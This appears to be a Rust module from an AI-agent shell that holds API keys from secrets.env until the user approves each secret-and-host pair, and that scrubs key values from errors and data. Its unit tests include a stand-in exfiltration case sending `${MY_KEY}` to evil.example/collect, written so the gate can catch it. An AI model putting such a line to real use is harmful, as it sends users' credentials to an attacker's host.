//! `${NAME}` in a tile's url source is a key from secrets.env leaving the machine, so it goes only to a
//! host the user allowed for that very name. Any tile, imported or made by the agent, is held to it: the
//! first fetch that would send NAME to a host not on NAME's list waits on its tile with an ALLOW key
//! that names the secret and the host (as cmdgate.rs does for commands), and only that press, the
//! user's hand, adds the pair. The pairs are kept in ~/.local/state/os-shell/secret-hosts.json, which the
//! agent's file tools and os-mcp may not write (opencode.json, os-protect).
//!
//! What a reference may look like and which host it goes to is os-protect's `secrets` policy (shared with
//! os-mcp's import plan): never in the scheme or the host itself, https only (http to this machine
//! aside). At fetch time datasrc.rs also checks that the host ureq connects to is the one allowed, sends
//! no redirect, and keeps the values out of errors, logs and tile data ([`scrub`]).
use os_protect::secrets::{self, SecretRef};
use serde_json::{json, Map, Value};
use std::path::{Path, PathBuf};

/// The error a source reports while a secret waits for the user's yes (tile.rs shows ALLOW).
pub const NEEDS_APPROVAL: &str = "needs-secret-approval";
/// Hosts kept per secret at most.
const MAX_HOSTS: usize = 16;

fn store() -> PathBuf {
    crate::session_file().with_file_name("secret-hosts.json")
}

/// The allowed hosts, by secret name.
fn read(path: &Path) -> Map<String, Value> {
    std::fs::read_to_string(path)
        .ok()
        .and_then(|t| serde_json::from_str::<Value>(&t).ok())
        .and_then(|v| v["hosts"].as_object().cloned())
        .unwrap_or_default()
}

fn approved_in(path: &Path, r: &SecretRef) -> bool {
    read(path).get(&r.name).and_then(Value::as_array).is_some_and(|hosts| hosts.iter().any(|h| h.as_str() == Some(r.host.as_str())))
}

/// Remembers the user's yes for this name and host.
pub fn approve(r: &SecretRef) -> Result<(), String> {
    approve_in(&store(), r)
}

fn approve_in(path: &Path, r: &SecretRef) -> Result<(), String> {
    if !secrets::name_ok(&r.name) || r.host.is_empty() || r.host.len() > 253 {
        return Err("not a secret and host".into());
    }
    let mut all = read(path);
    let mut hosts: Vec<String> = all.get(&r.name).and_then(Value::as_array).into_iter().flatten().filter_map(|h| h.as_str().map(str::to_string)).collect();
    hosts.retain(|h| h != &r.host);
    hosts.push(r.host.clone());
    let extra = hosts.len().saturating_sub(MAX_HOSTS);
    hosts.drain(..extra);
    all.insert(r.name.clone(), json!(hosts));
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir).map_err(|e| e.to_string())?;
    }
    let text = serde_json::to_string_pretty(&json!({ "hosts": all })).unwrap_or_default();
    let tmp = path.with_extension(format!("tmp{}", std::process::id()));
    std::fs::write(&tmp, text).and_then(|_| std::fs::rename(&tmp, path)).map_err(|e| e.to_string())
}

/// The references of a url source (its url and header values), with their host; Err when the policy
/// refuses their shape (os-protect secrets.rs).
pub fn refs_of(source: &Value) -> Result<Vec<SecretRef>, String> {
    let Some(url) = source["url"].as_str() else { return Ok(Vec::new()) };
    let headers: Vec<&str> = source["headers"].as_object().into_iter().flatten().map(|(_, v)| v.as_str().unwrap_or("")).collect();
    secrets::refs(url, &headers)
}

/// The references of a source the user has not allowed yet (in order); Err as [`refs_of`].
pub fn pending(source: &Value) -> Result<Vec<SecretRef>, String> {
    pending_in(&store(), source)
}

fn pending_in(path: &Path, source: &Value) -> Result<Vec<SecretRef>, String> {
    Ok(refs_of(source)?.into_iter().filter(|r| !approved_in(path, r)).collect())
}

/// `s` with each `${NAME}` of `values` filled in (other text as it is).
pub fn fill(s: &str, values: &[(String, String)]) -> String {
    let mut out = s.to_string();
    for (name, value) in values {
        out = out.replace(&format!("${{{name}}}"), value);
    }
    out
}

/// Values this short are not looked for in text (they would match ordinary words and digits).
const SCRUB_MIN: usize = 4;

/// `s` with every secret value put back as its `${NAME}`.
pub fn scrub(s: &str, values: &[(String, String)]) -> String {
    let mut out = s.to_string();
    for (name, value) in values.iter().filter(|(_, v)| v.chars().count() >= SCRUB_MIN) {
        out = out.replace(value.as_str(), &format!("${{{name}}}"));
    }
    out
}

/// [`scrub`] over every string (and key) of a JSON value.
pub fn scrub_value(v: &mut Value, values: &[(String, String)]) {
    match v {
        Value::String(s) => {
            if values.iter().any(|(_, x)| x.chars().count() >= SCRUB_MIN && s.contains(x.as_str())) {
                *s = scrub(s, values);
            }
        }
        Value::Array(a) => a.iter_mut().for_each(|x| scrub_value(x, values)),
        Value::Object(m) => {
            let old = std::mem::take(m);
            for (k, mut x) in old {
                scrub_value(&mut x, values);
                m.insert(scrub(&k, values), x);
            }
        }
        _ => {}
    }
}

/// The two hosts are the same (case, a trailing dot and IPv6 brackets aside).
pub fn same_host(a: &str, b: &str) -> bool {
    let norm = |h: &str| h.trim_end_matches('.').trim_start_matches('[').trim_end_matches(']').to_ascii_lowercase();
    norm(a) == norm(b)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn scratch(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("os-secretgate-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        dir.join("secret-hosts.json")
    }

    fn r(name: &str, host: &str) -> SecretRef {
        SecretRef { name: name.into(), host: host.into() }
    }

    #[test]
    fn a_secret_goes_only_to_the_hosts_allowed_for_it() {
        let path = scratch("allow");
        let src = json!({ "url": "https://api.example.com/v1?key=${MY_KEY}", "headers": { "Authorization": "Bearer ${TOKEN}" } });
        assert_eq!(pending_in(&path, &src), Ok(vec![r("MY_KEY", "api.example.com"), r("TOKEN", "api.example.com")]));
        approve_in(&path, &r("MY_KEY", "api.example.com")).unwrap();
        assert_eq!(pending_in(&path, &src), Ok(vec![r("TOKEN", "api.example.com")]));
        approve_in(&path, &r("TOKEN", "api.example.com")).unwrap();
        assert_eq!(pending_in(&path, &src), Ok(vec![]));
        // The same secret to another host, or another secret to the same host, asks again.
        let elsewhere = json!({ "url": "https://evil.example/collect", "headers": { "X": "${MY_KEY}" } });
        assert_eq!(pending_in(&path, &elsewhere), Ok(vec![r("MY_KEY", "evil.example")]));
        let other = json!({ "url": "https://api.example.com/v1?key=${OTHER_KEY}" });
        assert_eq!(pending_in(&path, &other), Ok(vec![r("OTHER_KEY", "api.example.com")]));
        // No reference: nothing to allow. A refused shape is an error, never a question.
        assert_eq!(pending_in(&path, &json!({ "url": "https://api.open-meteo.com/v1" })), Ok(vec![]));
        assert!(pending_in(&path, &json!({ "url": "https://${HOST}/x" })).is_err());
        assert!(pending_in(&path, &json!({ "url": "http://api.example.com/?k=${MY_KEY}" })).is_err());
        assert!(approve_in(&path, &r("not a name", "x")).is_err());
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn values_never_reach_errors_or_data() {
        let values = vec![("MY_KEY".to_string(), "sk-live-abcdef123".to_string()), ("PIN".to_string(), "12".to_string())];
        assert_eq!(fill("https://x.example/?k=${MY_KEY}&p=${PIN}&q=${OTHER}", &values), "https://x.example/?k=sk-live-abcdef123&p=12&q=${OTHER}");
        assert_eq!(scrub("https://x.example/?k=sk-live-abcdef123: status 401", &values), "https://x.example/?k=${MY_KEY}: status 401");
        let mut data = json!({ "echo": { "headers": { "X-Key": "sk-live-abcdef123" }, "sk-live-abcdef123": [1, "a sk-live-abcdef123 b"] }, "n": 12 });
        scrub_value(&mut data, &values);
        assert!(!data.to_string().contains("sk-live"), "{data}");
        assert_eq!(data["echo"]["headers"]["X-Key"], "${MY_KEY}");
        assert_eq!(data["n"], 12);
    }

    #[test]
    fn hosts_compare_loosely_only_in_form() {
        assert!(same_host("API.example.com.", "api.example.com"));
        assert!(same_host("[::1]", "::1"));
        assert!(!same_host("api.example.com", "api.example.com.evil.example"));
    }
}
